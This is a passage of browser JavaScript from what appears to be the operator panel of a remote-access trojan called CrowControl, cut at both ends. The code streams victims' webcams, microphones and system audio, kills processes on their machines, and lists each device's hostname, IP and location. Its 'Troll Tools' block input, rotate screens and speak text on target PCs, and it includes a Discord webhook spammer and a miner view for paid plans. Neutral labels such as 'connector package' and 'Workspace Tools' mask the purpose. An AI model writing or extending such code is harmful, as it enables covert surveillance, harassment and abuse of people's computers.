      if (!u || seen.has(u)) return;
      seen.add(u);
      out.push(u);
    });
    return out;
  }

  function extraWebhookInputChanged() {
    _whState.live = [];
    const res = document.getElementById('wh-results');
    if (res) res.innerHTML = '';
    const st = document.getElementById('wh-status');
    if (st && !_whState.running) st.textContent = 'Webhooks changed - click Check Webhooks again.';
  }

  function extraRenderWhResults(results) {
    const box = document.getElementById('wh-results');
    if (!box) return;
    box.innerHTML = (results || []).map(r => {
      const meta = r.live
        ? `live${r.name ? ' &middot; ' + escHtml(r.name) : ''}${r.channelId ? ' &middot; channel ' + escHtml(String(r.channelId)) : ''}`
        : escHtml(r.error || 'Invalid');
      return `<div class="wh-row"><span class="wh-pill ${r.live ? 'live' : 'dead'}">${r.live ? 'LIVE' : 'DEAD'}</span><span class="wh-url">${escHtml(r.url || '')}</span><span style="font-size:11px;color:var(--text-2)">${meta}</span></div>`;
    }).join('');
  }

  async function extraCheckWebhooks() {
    const urls = extraWhUrls();
    const st = document.getElementById('wh-status');
    if (!urls.length) { if (st) st.textContent = 'Paste at least one Discord webhook URL.'; return; }
    if (urls.length > 50) { if (st) st.textContent = 'Maximum 50 webhooks at once.'; return; }
    const btn = document.getElementById('wh-check-btn');
    if (btn) { btn.disabled = true; btn.textContent = 'Checking...'; }
    if (st) st.textContent = `Checking ${urls.length} webhook${urls.length === 1 ? '' : 's'}...`;
    try {
      const token = localStorage.getItem('cc_auth_token') || '';
      const r = await fetch('/api/extra/webhook/check', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json', 'Authorization': 'Bearer ' + token },
        body: JSON.stringify({ urls }),
      });
      const d = await r.json().catch(() => ({}));
      const results = Array.isArray(d.results) ? d.results : [];
      const liveCount = results.filter(x => x.live).length;
      _whState.live = results.filter(x => x.live).map(x => x.url);
      extraRenderWhResults(results);
      if (st) st.textContent = `${liveCount}/${urls.length} webhook${urls.length === 1 ? '' : 's'} live.`;
      extraWhLog(`Check finished: ${liveCount}/${urls.length} live.`);
    } catch (e) {
      if (st) st.textContent = 'Check failed: ' + e.message;
      extraWhLog('Check failed: ' + e.message);
    } finally {
      if (btn) { btn.disabled = false; btn.textContent = 'Check Webhooks'; }
    }
  }

  async function extraStartSpam() {
    if (_whState.running) return;
    const allUrls = extraWhUrls();
    const st = document.getElementById('wh-status');
    if (!allUrls.length) { if (st) st.textContent = 'Paste at least one Discord webhook URL.'; return; }
    if (!_whState.live.length) {
      if (st) st.textContent = 'Click "Check Webhooks" first.';
      return;
    }
    const contentEl = document.getElementById('wh-content');
    const content = String((contentEl && contentEl.value) || '').slice(0, 2000);
    if (!content.trim()) { if (st) st.textContent = 'Write a notification message first.'; return; }
    const delay = Math.max(0, Math.min(60000, parseInt((document.getElementById('wh-delay') || {}).value, 10) || 0));
    const rounds = Math.max(0, parseInt((document.getElementById('wh-count') || {}).value, 10) || 0);
    _whState.running = true;
    _whState.sent = 0;
    _whState.failed = 0;
    const startBtn = document.getElementById('wh-start-btn');
    const stopBtn = document.getElementById('wh-stop-btn');
    if (startBtn) { startBtn.disabled = true; startBtn.style.opacity = '0.6'; }
    if (stopBtn) stopBtn.style.display = '';
    extraWhLog(`Starting notifications to ${_whState.live.length} reachable webhook${_whState.live.length === 1 ? '' : 's'} as CrowControl...`);
    const token = localStorage.getItem('cc_auth_token') || '';
    const sleep = ms => new Promise(res => setTimeout(res, ms));
    let round = 0;
    try {
      while (_whState.running && (!rounds || round < rounds)) {
        round++;
        for (const url of _whState.live) {
          if (!_whState.running) break;
          try {
            const r = await fetch('/api/extra/webhook/send', {
              method: 'POST',
              headers: { 'Content-Type': 'application/json', 'Authorization': 'Bearer ' + token },
              body: JSON.stringify({ url, content }),
            });
            const d = await r.json().catch(() => ({}));
            if (d.ok) {
              _whState.sent++;
              if (_whState.sent <= 20 || _whState.sent % 10 === 0) extraWhLog(`Sent #${_whState.sent} -> ${url.slice(-24)}`);
            } else {
              _whState.failed++;
              extraWhLog(`Fail (${d.status || r.status || '?'}): ${d.error || 'error'}`);
              if (d.retryAfter) await sleep(Math.min(30000, Math.ceil(Number(d.retryAfter) * 1000)));
            }
          } catch (e) {
            _whState.failed++;
            extraWhLog('Send error: ' + e.message);
          }
          if (st) st.textContent = `Spamming as crowc.zip... sent ${_whState.sent} | failed ${_whState.failed} | round ${round}`;
          if (delay > 0) await sleep(delay);
        }
      }
      extraWhLog(`Stopped. Total sent: ${_whState.sent}, failed: ${_whState.failed}.`);
      if (st) st.textContent = `Stopped. Sent ${_whState.sent} | failed ${_whState.failed}.`;
    } finally {
      _whState.running = false;
      if (startBtn) { startBtn.disabled = false; startBtn.style.opacity = ''; }
      if (stopBtn) stopBtn.style.display = 'none';
    }
  }

  function extraStopSpam() {
    if (!_whState.running) return;
    _whState.running = false;
    extraWhLog('Stop requested...');
  }

  function extraClearLog() {
    const el = document.getElementById('wh-log');
    if (el) el.textContent = 'Ready.';
  }

  // ── Navigation ────────────────────────────────────────────────────────────────
  function showView(view) {
    let viewName = view;
    let navName = view;
    if (view === 'miner' || view === 'miners') {
      const isPro = isProPlan();
      if (!isPro) {
        showProRequired('miner');
        return;
      }
      showComingSoonModal('Compute', "This feature will be added in the nearest future update. We're actively working on it!");
      return;
    }
    document.querySelectorAll('.view').forEach(v => v.classList.remove('active'));
    document.querySelectorAll('.nav-item').forEach(n => n.classList.remove('active'));
    document.getElementById(`view-${viewName}`)?.classList.add('active');
    document.getElementById(`nav-${navName}`)?.classList.add('active');
    const titles = { dashboard: 'Dashboard', devices: 'Devices', builder: 'Connector Setup', stats: 'Usage', features: 'Features', pricing: 'Pricing & Plans', miner: 'Compute', miners: 'Compute', settings: 'Account & Settings', extra: 'Workspace Tools' };
    const pageTitle = document.getElementById('page-title');
    if (pageTitle) pageTitle.textContent = titles[viewName] || 'Dashboard';
    if (viewName === 'miners') {
      try { initMinerUI(); } catch (e) {}
    }
    if (view === 'settings' && _ccUser) {
      populateSettingsView(_ccUser);
      refreshNotifyWebhook();
    }
    if (view === 'stats') {
      loadStats();
    }
  }

  function refreshDevices() { send({ type: 'ping_devices' }); }

  // ── Stats (online timelines + connected devices) ──────────────────────────
  let statsRange = '24h';
  let statsData = null;
  let statsReqSeq = 0;
  let statsReloadTimer = null;

  function isStatsViewActive() {
    const v = document.getElementById('view-stats');
    return !!(v && v.classList.contains('active'));
  }

  function statsSetRange(range) {
    if (range !== '24h' && range !== '7d' && range !== '30d') return;
    statsRange = range;
    document.querySelectorAll('.stats-range-btn').forEach(btn => {
      const on = btn.getAttribute('data-range') === range;
      btn.classList.toggle('active', on);
      btn.setAttribute('aria-selected', on ? 'true' : 'false');
    });
    loadStats();
  }

  function statsRefresh() { loadStats(); }

  function scheduleStatsReload() {
    if (!isStatsViewActive()) return;
    clearTimeout(statsReloadTimer);
    statsReloadTimer = setTimeout(loadStats, 1200);
  }

  function loadStats() {
    const token = localStorage.getItem('cc_auth_token') || '';
    if (!token) return;
    const seq = ++statsReqSeq;
    const rangeAtRequest = statsRange;
    const refreshBtn = document.getElementById('stats-refresh-btn');
    if (refreshBtn) refreshBtn.disabled = true;
    const url = '/api/stats?range=' + encodeURIComponent(rangeAtRequest) + '&tz=' + new Date().getTimezoneOffset();
    fetch(url, { headers: { 'Authorization': 'Bearer ' + token }, cache: 'no-store' })
      .then(r => r.json().then(data => ({ ok: r.ok, data })))
      .then(res => {
        if (seq !== statsReqSeq) return;
        if (refreshBtn) refreshBtn.disabled = false;
        if (!res.ok) { showStatsError((res.data && res.data.error) || 'Could not load stats.'); return; }
        if (rangeAtRequest !== statsRange) return;
        statsData = res.data;
        renderStats();
      })
      .catch(() => {
        if (seq !== statsReqSeq) return;
        if (refreshBtn) refreshBtn.disabled = false;
        showStatsError('Could not reach the server.');
      });
  }

  function showStatsError(msg) {
    const empty = document.getElementById('stats-chart-empty');
    if (empty) { empty.textContent = msg; empty.style.display = 'flex'; }
    const body = document.getElementById('stats-devices-body');
    if (body) body.innerHTML = '<tr><td colspan="8" class="stats-empty">' + escHtml(msg) + '</td></tr>';
  }

  function statsNiceMax(v) {
    if (v <= 5) return Math.max(1, v);
    const step = v <= 20 ? 5 : v <= 50 ? 10 : v <= 100 ? 20 : 50;
    return Math.ceil(v / step) * step;
  }

  function statsBucketLabel(ts, range) {
    const dt = new Date(ts);
    if (range === '24h') return dt.toLocaleTimeString([], { hour: '2-digit', minute: '2-digit', hour12: false });
    if (range === '7d') return dt.toLocaleDateString([], { weekday: 'short' });
    return dt.toLocaleDateString([], { month: 'short', day: 'numeric' });
  }

  function statsBucketTitle(ts, range) {
    const dt = new Date(ts);
    if (range === '24h') {
      const end = new Date(ts + 3600000);
      return dt.toLocaleTimeString([], { hour: '2-digit', minute: '2-digit', hour12: false }) + ' - ' +
             end.toLocaleTimeString([], { hour: '2-digit', minute: '2-digit', hour12: false });
    }
    if (range === '7d') return dt.toLocaleDateString([], { weekday: 'short', month: 'short', day: 'numeric' });
    return dt.toLocaleDateString([], { month: 'short', day: 'numeric', year: 'numeric' });
  }

  function fmtDuration(ms) {
    if (!ms || ms <= 0) return '0m';
    const totalMin = Math.floor(ms / 60000);
    if (totalMin < 1) return '<1m';
    const days = Math.floor(totalMin / 1440);
    const hours = Math.floor((totalMin % 1440) / 60);
    const mins = totalMin % 60;
    if (days > 0) return days + 'd ' + hours + 'h';
    if (hours > 0) return hours + 'h ' + mins + 'm';
    return mins + 'm';
  }

  function fmtAgo(ts) {
    if (!ts) return 'Never';
    const s = Math.max(0, Math.floor((Date.now() - ts) / 1000));
    if (s < 60) return 'just now';
    if (s < 3600) return Math.floor(s / 60) + 'm ago';
    if (s < 86400) return Math.floor(s / 3600) + 'h ' + Math.floor((s % 3600) / 60) + 'm ago';
    return Math.floor(s / 86400) + 'd ago';
  }

  function fmtDateTime(ts) {
    if (!ts) return '—';
    const dt = new Date(ts);
    const sameYear = dt.getFullYear() === new Date().getFullYear();
    return dt.toLocaleString([], sameYear
      ? { month: 'short', day: 'numeric', hour: '2-digit', minute: '2-digit' }
      : { year: 'numeric', month: 'short', day: 'numeric', hour: '2-digit', minute: '2-digit' });
  }

  function renderStatsChart(d) {
    const barsEl = document.getElementById('stats-bars');
    const xEl = document.getElementById('stats-xaxis');
    const yEl = document.getElementById('stats-yaxis');
    const emptyEl = document.getElementById('stats-chart-empty');
    if (!barsEl || !xEl || !yEl) return;
    const buckets = Array.isArray(d.buckets) ? d.buckets : [];
    const n = buckets.length;
    if (!n) { barsEl.innerHTML = ''; xEl.innerHTML = ''; return; }
    const maxVal = Math.max(1, ...buckets.map(b => Number(b.v) || 0));
    const niceMax = statsNiceMax(maxVal);
    const midVal = niceMax / 2;
    const fmtAxis = (v) => Number.isInteger(v) ? String(v) : v.toFixed(1);

    yEl.innerHTML = '<span>' + fmtAxis(niceMax) + '</span><span>' + fmtAxis(midVal) + '</span><span>0</span>';

    barsEl.innerHTML = buckets.map((b, i) => {
      const v = Math.max(0, Number(b.v) || 0);
      const pct = Math.max(0, Math.min(100, (v / niceMax) * 100));
      const isCurrent = i === n - 1;
      const label = statsBucketTitle(b.t, d.range) + ' · ' + v + ' online';
      return '<div class="stats-bar' + (isCurrent ? ' is-current' : '') + (v > 0 ? ' has-value' : '') +
             '" title="' + escHtml(label) + '" data-value="' + v + '">' +
             '<div class="stats-bar-fill" style="height:' + pct + '%"></div></div>';
    }).join('');

    const step = d.range === '24h' ? 3 : d.range === '7d' ? 1 : 5;
    const showCurrent = d.range !== '7d';
    xEl.style.gridTemplateColumns = 'repeat(' + n + ', minmax(0, 1fr))';
    xEl.innerHTML = buckets.map((b, i) => {
      const isLast = i === n - 1;
      let text = '';
      if (isLast && showCurrent) text = 'Now';
      else if (i % step === 0) text = statsBucketLabel(b.t, d.range);
      return '<span class="stats-xlabel">' + escHtml(text) + '</span>';
    }).join('');

    if (emptyEl) {
      const anyOnline = buckets.some(b => (Number(b.v) || 0) > 0);
      if (anyOnline) {
        emptyEl.style.display = 'none';
      } else {
        const hasDevices = Array.isArray(d.devices) && d.devices.length > 0;
        emptyEl.textContent = hasDevices ? 'No devices were online in this period.' : 'No devices connected yet.';
        emptyEl.style.display = 'flex';
      }
    }
  }

  function renderStatsDevices(d) {
    const body = document.getElementById('stats-devices-body');
    if (!body) return;
    const list = Array.isArray(d.devices) ? d.devices : [];
    const onlineCount = (d.summary && d.summary.online) || 0;
    const sub = document.getElementById('stats-devices-sub');
    if (sub) sub.textContent = list.length + ' device' + (list.length === 1 ? '' : 's') + ' · ' + onlineCount + ' online';
    if (!list.length) {
      body.innerHTML = '<tr><td colspan="8" class="stats-empty">No devices yet. Create and open a connector package to see it here.</td></tr>';
      return;
    }
    body.innerHTML = list.map(dev => {
      const online = !!dev.online;
      const loc = [dev.city, dev.country].filter(v => v && v !== 'N/A').join(', ') || 'Unknown';
      const when = online
        ? escHtml(fmtDateTime(dev.connectedAt)) + ' <span class="stats-when-sub">(' + escHtml(fmtDuration(Date.now() - (dev.connectedAt || Date.now()))) + ' online)</span>'
        : escHtml(fmtDateTime(dev.lastSeen)) + ' <span class="stats-when-sub">(' + escHtml(fmtAgo(dev.lastSeen)) + ')</span>';
      return '<tr class="stats-device-row' + (online ? ' is-online' : '') + '">' +
        '<td><span class="stats-device-name">' + escHtml(dev.hostname || 'Unknown') + '</span><span class="stats-device-id">' + escHtml(String(dev.id || '').slice(0, 8)) + '</span></td>' +
        '<td><span class="stats-status ' + (online ? 'online' : 'offline') + '"><i aria-hidden="true"></i>' + (online ? 'Online' : 'Offline') + '</span></td>' +
        '<td>' + escHtml(dev.os || '—') + '</td>' +
        '<td>' + escHtml(loc) + '</td>' +
        '<td class="stats-mono">' + escHtml(dev.ip || 'N/A') + '</td>' +
        '<td class="stats-when">' + when + '</td>' +
        '<td class="stats-num">' + (Number(dev.sessions) || 0) + '</td>' +
        '<td class="stats-num">' + escHtml(fmtDuration(dev.uptimeMs)) + '</td>' +
      '</tr>';
    }).join('');
  }

  function renderStats() {
    const d = statsData;
    if (!d) return;
    const s = d.summary || {};
    const rangeLabel = d.label || 'Last 24 hours';
    const unit = d.range === '24h' ? 'per hour' : 'per day';
    const setText = (id, val) => { const el = document.getElementById(id); if (el) el.textContent = val; };
    setText('stats-online', String(s.online || 0));
    setText('stats-online-sub', 'of ' + (s.total || 0) + ' device' + ((s.total || 0) === 1 ? '' : 's'));
    setText('stats-peak', String(s.peak || 0));
    setText('stats-peak-sub', rangeLabel.toLowerCase());
    setText('stats-avg', String(s.avg != null ? s.avg : 0));
    setText('stats-avg-sub', unit);
    setText('stats-connections', String(s.connections || 0));
    setText('stats-connections-sub', 'in ' + rangeLabel.toLowerCase());
    setText('stats-live-label', (s.online || 0) + ' online now');
    setText('stats-timeline-sub', rangeLabel);
    setText('stats-generated', 'Updated ' + new Date(d.generatedAt || Date.now()).toLocaleTimeString([], { hour: '2-digit', minute: '2-digit', second: '2-digit' }));
    const live = document.getElementById('stats-live');
    if (live) live.classList.toggle('has-online', (s.online || 0) > 0);
    renderStatsChart(d);
    renderStatsDevices(d);
  }

  setInterval(() => {
    if (!document.hidden && isStatsViewActive()) loadStats();
  }, 30000);

  // ── Helpers ───────────────────────────────────────────────────────────────────
  function escHtml(s) {
    return String(s).replace(/[&<>"']/g, c => ({ '&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;',"'":'&#39;' }[c]));
  }
  function escAttr(s) { return String(s).replace(/"/g,'&quot;').replace(/'/g,'&#39;'); }
  function formatAge(s) {
    if (s < 60) return `${s}s ago`;
    if (s < 3600) return `${Math.floor(s/60)}m ago`;
    return `${Math.floor(s/3600)}h ago`;
  }
  function formatSize(b) {
    if (!b) return '0 B';
    if (b < 1024) return `${b} B`;
    if (b < 1048576) return `${(b/1024).toFixed(1)} KB`;
    if (b < 1073741824) return `${(b/1048576).toFixed(1)} MB`;
    return `${(b/1073741824).toFixed(2)} GB`;
  }
  function formatDate(ts) {
    return new Date(ts * 1000).toLocaleDateString(undefined, { month:'short', day:'numeric', year:'2-digit' });
  }

  // ── Processes ────────────────────────────────────────────────────────────────
  let currentProcesses = [];
  function refreshProcesses() {
    if (!activeDeviceId) return;
    document.getElementById('ps-list').innerHTML = '<div style="padding:20px;text-align:center;color:var(--text-3)">Loading…</div>';
    send({ type: 'ps_list', deviceId: activeDeviceId });
  }

  function handlePsListData(msg) {
    currentProcesses = msg.processes || [];
    renderProcesses(document.getElementById('ps-search').value);
  }

  function filterProcesses(query) {
    renderProcesses(query);
  }

  function renderProcesses(query) {
    const listEl = document.getElementById('ps-list');
    listEl.innerHTML = '';
    const q = (query || '').toLowerCase();
    
    let filtered = currentProcesses;
    if (q) {
      filtered = filtered.filter(p => p.name.toLowerCase().includes(q) || String(p.pid).includes(q));
    }

    if (filtered.length === 0) {
      listEl.innerHTML = '<div style="padding:20px;text-align:center;color:var(--text-3)">No processes found</div>';
      return;
    }

    filtered.forEach(p => {
      const row = document.createElement('div');
      row.style.cssText = 'display:grid;grid-template-columns:1fr 52px 56px 64px;gap:0;border-bottom:1px solid var(--border);align-items:center';
      
      const memMb = (p.mem / 1024 / 1024).toFixed(1);
      
      row.innerHTML = `
        <div style="padding:4px 10px;white-space:nowrap;overflow:hidden;text-overflow:ellipsis" title="${escAttr(p.name)}">${escHtml(p.name)}</div>
        <div style="padding:4px;text-align:right;color:var(--text-3)">${p.pid}</div>
        <div style="padding:4px;text-align:right;color:var(--text-2)">${memMb}M</div>
        <div style="padding:4px;text-align:right;display:flex;align-items:center;justify-content:flex-end;gap:4px">
          <span style="color:${p.cpu > 5 ? 'var(--accent)' : 'var(--text-2)'}">${p.cpu}%</span>
          <button class="vbtn" style="padding:2px 4px;font-size:10px;color:#ef4444" title="Kill process" data-pname="${escAttr(p.name)}">×</button>
        </div>
      `;
      row.querySelector('button').onclick = () => {
        if(confirm(`Kill all instances of ${p.name}?`)) {
          send({ type: 'ps_kill', deviceId: activeDeviceId, name: p.name });
        }
      };
      listEl.appendChild(row);
    });
  }

  function handlePsKillResult(msg) {
    if (msg.errors && msg.errors.length > 0) {
      alert(`Killed ${msg.killed} processes, but encountered errors: ${msg.errors.join(', ')}`);
    }
  }

  // ── Webcam ──────────────────────────────────────────────────────────────────
  const webcamCanvas = document.getElementById('webcam-canvas');
  const webcamCtx    = webcamCanvas.getContext('2d');
  const webcamPh     = document.getElementById('webcam-placeholder');
  const webcamErr    = document.getElementById('webcam-error');
  const btnWcStart   = document.getElementById('btn-webcam-start');
  const btnWcStop    = document.getElementById('btn-webcam-stop');
  const wcLiveBadge  = document.getElementById('webcam-live-badge');

  let webcamImage = new Image();
  webcamImage.onload = () => {
    webcamCanvas.width = webcamImage.width;
    webcamCanvas.height = webcamImage.height;
    webcamCtx.drawImage(webcamImage, 0, 0);
  };

  function startWebcam() {
    if (!activeDeviceId) return;
    send({ type: 'webcam_start', deviceId: activeDeviceId });
    btnWcStart.disabled = true;
    btnWcStop.disabled = false;
    wcLiveBadge.style.display = 'inline-block';
    webcamErr.style.display = 'none';
  }

  function stopWebcam() {
    if (!activeDeviceId) return;
    send({ type: 'webcam_stop', deviceId: activeDeviceId });
    btnWcStart.disabled = false;
    btnWcStop.disabled = true;
    wcLiveBadge.style.display = 'none';
    webcamCanvas.style.display = 'none';
    webcamPh.style.display = 'block';
  }

  function handleWebcamFrame(msg) {
    webcamCanvas.style.display = 'block';
    webcamPh.style.display = 'none';
    webcamImage.src = 'data:image/jpeg;base64,' + msg.data;
  }

  function handleWebcamError(msg) {
    webcamErr.style.display = 'block';
    webcamErr.textContent = msg.msg || 'Camera error';
    stopWebcam();
  }

  // ── Microphone ──────────────────────────────────────────────────────────────
  const $btnMicStart = document.getElementById('btn-mic-start');
  const $btnMicStop = document.getElementById('btn-mic-stop');
  const $micStatus = document.getElementById('mic-status');
  const $micError = document.getElementById('mic-error');
  
  let audioCtx = null;

  function startMic() {
    if (!activeDeviceId) return;
    if (!audioCtx) {
      audioCtx = new (window.AudioContext || window.webkitAudioContext)({ sampleRate: 16000 });
    }
    if (audioCtx.state === 'suspended') {
      audioCtx.resume();
    }
    send({ type: 'mic_start', deviceId: activeDeviceId });
    $btnMicStart.disabled = true;
    $btnMicStop.disabled = false;
    $micStatus.textContent = 'Listening (Live)';
    $micStatus.style.color = '#22c55e';
    $micError.style.display = 'none';
  }

  function stopMic() {
    if (!activeDeviceId) return;
    send({ type: 'mic_stop', deviceId: activeDeviceId });
    $btnMicStart.disabled = false;
    $btnMicStop.disabled = true;
    $micStatus.textContent = 'Microphone offline';
    $micStatus.style.color = 'var(--text-3)';
  }

  function handleMicChunk(msg) {
    if (!audioCtx || audioCtx.state !== 'running') return;
    
    // Decode base64 to binary
    const binary = atob(msg.data);
    const len = binary.length;
    // It's 16-bit PCM, so length is len/2 shorts
    const buffer = audioCtx.createBuffer(1, len / 2, 16000);
    const channelData = buffer.getChannelData(0);
    
    const view = new DataView(new ArrayBuffer(len));
    for (let i = 0; i < len; i++) {
        view.setUint8(i, binary.charCodeAt(i));
    }
    for (let i = 0; i < len / 2; i++) {
        channelData[i] = view.getInt16(i * 2, true) / 32768.0;
    }
    
    const source = audioCtx.createBufferSource();
    source.buffer = buffer;
    source.connect(audioCtx.destination);
    source.start();
  }

  function handleMicError(msg) {
    $micError.style.display = 'block';
    $micError.textContent = msg.error || 'Microphone error';
    stopMic();
  }

  // ── Target system audio ("Listen Audio" button next to Fullscreen) ───────────
  // Hears everything the target PC is playing (captured via WASAPI loopback on the agent).
  let sysAudioActive = false;
  let sysAudioCtx = null;
  let sysAudioNextTime = 0;
  let sysAudioAcked = false;
  let sysAudioGotChunk = false;
  let sysAudioAckTimer = null;

  function _sysAudioUpdateBtn() {
    const lbl = document.getElementById('btn-audio-listen-label');
    const btn = document.getElementById('btn-audio-listen');
    let text = 'Audio: OFF';
    let color = '';
    let border = '';
    if (sysAudioActive) {
      if (!sysAudioAcked) { text = 'Audio: Connecting...'; color = '#fbbf24'; border = '#fbbf24'; }
      else if (!sysAudioGotChunk) { text = 'Audio: ON (waiting for sound)'; color = '#fbbf24'; border = '#fbbf24'; }
      else { text = 'Audio: ON'; color = '#22c55e'; border = '#22c55e'; }
    }
    if (lbl) lbl.textContent = text;
    if (btn) { btn.style.borderColor = border; btn.style.color = color; }
  }

  function _sysAudioClearTimers() {
    if (sysAudioAckTimer) { clearTimeout(sysAudioAckTimer); sysAudioAckTimer = null; }
  }

  function _sysAudioEnsureCtx() {
    if (!sysAudioCtx) {
      const AC = window.AudioContext || window.webkitAudioContext;
      sysAudioCtx = new AC();
    }
    if (sysAudioCtx.state === 'suspended') sysAudioCtx.resume().catch(() => {});
    return sysAudioCtx;
  }

  function toggleAudioListen() {
    if (!activeDeviceId) { alert('Select a device first.'); return; }
    if (sysAudioActive) { stopAudioListen(); return; }
    try { _sysAudioEnsureCtx(); } catch (e) { alert('Audio playback is not supported in this browser.'); return; }
    sysAudioActive = true;
    sysAudioAcked = false;
    sysAudioGotChunk = false;
    sysAudioNextTime = 0;
    _sysAudioClearTimers();
    _sysAudioUpdateBtn();
    send({ type: 'sysaudio_start', deviceId: activeDeviceId });
    sysAudioAckTimer = setTimeout(() => {
      if (!sysAudioActive || sysAudioAcked || sysAudioGotChunk) return;
      sysAudioAcked = true;
      _sysAudioUpdateBtn();
      alert('No audio response from the device yet.\n\nPlay some sound on the device. If it stays silent, rebuild the connector package in Connector Setup and run it on the device - older connectors do not support system audio.');
    }, 3000);
  }

  function stopAudioListen(noSend) {
    const wasActive = sysAudioActive;
    sysAudioActive = false;
    sysAudioAcked = false;
    sysAudioGotChunk = false;
    sysAudioNextTime = 0;
    _sysAudioClearTimers();
    _sysAudioUpdateBtn();
    if (!noSend && wasActive && activeDeviceId) {
      send({ type: 'sysaudio_stop', deviceId: activeDeviceId });
    }
    if (sysAudioCtx) {
      try { sysAudioCtx.close(); } catch (e) {}
      sysAudioCtx = null;
    }
  }

  function handleSysaudioStarted(msg) {
    if (!sysAudioActive) return;
    sysAudioAcked = true;
    _sysAudioClearTimers();
    _sysAudioUpdateBtn();
  }

  function handleSysaudioChunk(msg) {
    if (!sysAudioActive || !msg || !msg.data) return;
    try {
      sysAudioAcked = true;
      if (!sysAudioGotChunk) { sysAudioGotChunk = true; _sysAudioUpdateBtn(); }
      const ctx = _sysAudioEnsureCtx();
      const bin = atob(msg.data);
      const len = bin.length >> 1;
      if (len < 1) return;
      const u8 = new Uint8Array(len * 2);
      for (let i = 0; i < len * 2; i++) u8[i] = bin.charCodeAt(i);
      const i16 = new Int16Array(u8.buffer);
      const buf = ctx.createBuffer(1, len, 16000);
      const ch = buf.getChannelData(0);
      for (let i = 0; i < len; i++) ch[i] = i16[i] / 32768;
      const src = ctx.createBufferSource();
      src.buffer = buf;
      src.connect(ctx.destination);
      const now = ctx.currentTime;
      if (sysAudioNextTime < now + 0.02) sysAudioNextTime = now + 0.05;
      src.start(sysAudioNextTime);
      sysAudioNextTime += buf.duration;
    } catch (e) {}
  }

  function handleSysaudioError(msg) {
    const err = (msg && msg.error) || 'Could not capture device audio';
    stopAudioListen(true);
    alert('Audio listen failed: ' + err);
  }

  // ── Troll Tools: Screen FX / Volume Takeover / Block Input ──────────────────
  function _trollStatus(text, color) {
    const el = document.getElementById('troll-status');
    if (el) { el.textContent = text; el.style.color = color || ''; }
  }
  function _trollHasDevice() {
    if (!activeDeviceId) { _trollStatus('Select a device first.', '#ef4444'); return false; }
    return true;
  }
  function screenFxRotate(degrees) {
    if (!_trollHasDevice()) return;
    const deg = parseInt(degrees, 10) || 0;
    send({ type: 'screen_rotate', deviceId: activeDeviceId, degrees: deg });
    _trollStatus('Rotating device screen to ' + deg + '°…', '#fbbf24');
  }
  function screenFxInvert(enabled) {
    if (!_trollHasDevice()) return;
    send({ type: 'screen_invert', deviceId: activeDeviceId, enabled: !!enabled });
    _trollStatus((enabled ? 'Inverting' : 'Restoring') + ' device screen colors…', '#fbbf24');
  }
  function monitorPower(on) {
    if (!_trollHasDevice()) return;
    send({ type: 'monitor_power', deviceId: activeDeviceId, on: !!on });
    _trollStatus('Turning device monitor ' + (on ? 'on' : 'off') + '…', '#fbbf24');
  }
  function volumeSet(level) {
    if (!_trollHasDevice()) return;
    const lv = Math.max(0, Math.min(100, parseInt(level, 10) || 0));
    send({ type: 'volume_set', deviceId: activeDeviceId, level: lv });
    _trollStatus('Setting device volume to ' + lv + '%…', '#fbbf24');
  }
  function volumeMute(mute) {
    if (!_trollHasDevice()) return;
    send({ type: 'volume_mute', deviceId: activeDeviceId, mute: !!mute });
    _trollStatus(mute ? 'Muting device audio…' : 'Unmuting device audio…', '#fbbf24');
  }
  function volumeChaos(sec) {
    if (!_trollHasDevice()) return;
    const s = Math.max(1, Math.min(120, parseInt(sec, 10) || 10));
    send({ type: 'volume_chaos', deviceId: activeDeviceId, duration: s });
    _trollStatus('Starting volume chaos for ' + s + 's…', '#fbbf24');
  }
  function volumeChaosStop() {
    if (!_trollHasDevice()) return;
    send({ type: 'volume_chaos_stop', deviceId: activeDeviceId });
    _trollStatus('Stopping volume chaos and restoring volume…', '#fbbf24');
  }
  function blockInput(sec) {
    if (!_trollHasDevice()) return;
    const s = Math.max(1, Math.min(300, parseInt(sec, 10) || 15));
    send({ type: 'block_input', deviceId: activeDeviceId, duration: s });
    _trollStatus('Blocking device mouse & keyboard for ' + s + 's…', '#fbbf24');
  }
  function unblockInput() {
    if (!_trollHasDevice()) return;
    send({ type: 'unblock_input', deviceId: activeDeviceId });
    _trollStatus('Unblocking device input…', '#fbbf24');
  }
  function handleScreenFxResult(msg) {
    const ok = msg && msg.success;
    const err = msg && msg.error ? (' (' + msg.error + ')') : '';
    if (msg.action === 'rotate') {
      _trollStatus(ok ? ('Screen rotated to ' + msg.degrees + '° — ' + msg.width + '×' + msg.height) : ('Rotate failed' + err), ok ? '#22c55e' : '#ef4444');
    } else if (msg.action === 'invert') {
      _trollStatus(ok ? (msg.enabled ? 'Screen colors inverted.' : 'Screen colors back to normal.') : ('Invert failed' + err), ok ? '#22c55e' : '#ef4444');
    } else if (msg.action === 'monitor') {
      _trollStatus(ok ? ('Monitor ' + (msg.on ? 'turned on.' : 'turned off.')) : ('Monitor command failed' + err), ok ? '#22c55e' : '#ef4444');
    }
  }
  function handleVolumeResult(msg) {
    const ok = msg && msg.success;
    const err = msg && msg.error ? (' (' + msg.error + ')') : '';
    if (msg.action === 'set') {
      _trollStatus(ok ? ('Device volume set to ' + msg.level + '%' + (msg.muted ? ' (muted)' : '')) : ('Volume change failed' + err), ok ? '#22c55e' : '#ef4444');
    } else if (msg.action === 'mute') {
      _trollStatus(ok ? (msg.muted ? 'Device audio muted.' : 'Device audio unmuted.') : ('Mute failed' + err), ok ? '#22c55e' : '#ef4444');
    } else if (msg.action === 'chaos') {
      _trollStatus(ok ? ('Volume chaos running for ' + msg.duration + 's — original volume restores automatically.') : ('Volume chaos failed' + err), ok ? '#22c55e' : '#ef4444');
    } else if (msg.action === 'chaos_stop') {
      _trollStatus('Volume chaos stopped — original volume restored.', '#22c55e');
    }
  }
  function ttsSpeak() {
    if (!_trollHasDevice()) return;
    const el = document.getElementById('troll-tts-text');
    const text = String((el && el.value) || '').trim();
    if (!text) { _trollStatus('Type some text for TTS first.', '#ef4444'); return; }
    const rate = parseInt((document.getElementById('troll-tts-rate') || {}).value, 10) || 0;
    let volume = parseInt((document.getElementById('troll-tts-vol') || {}).value, 10);
    if (isNaN(volume)) volume = 100;
    send({ type: 'tts_speak', deviceId: activeDeviceId, text: text.slice(0, 600), rate, volume });
    _trollStatus('Speaking on device…', '#fbbf24');
  }
  function ttsPreset(text) {
    const el = document.getElementById('troll-tts-text');
    if (el) el.value = text;
    ttsSpeak();
  }
  function handleTtsResult(msg) {
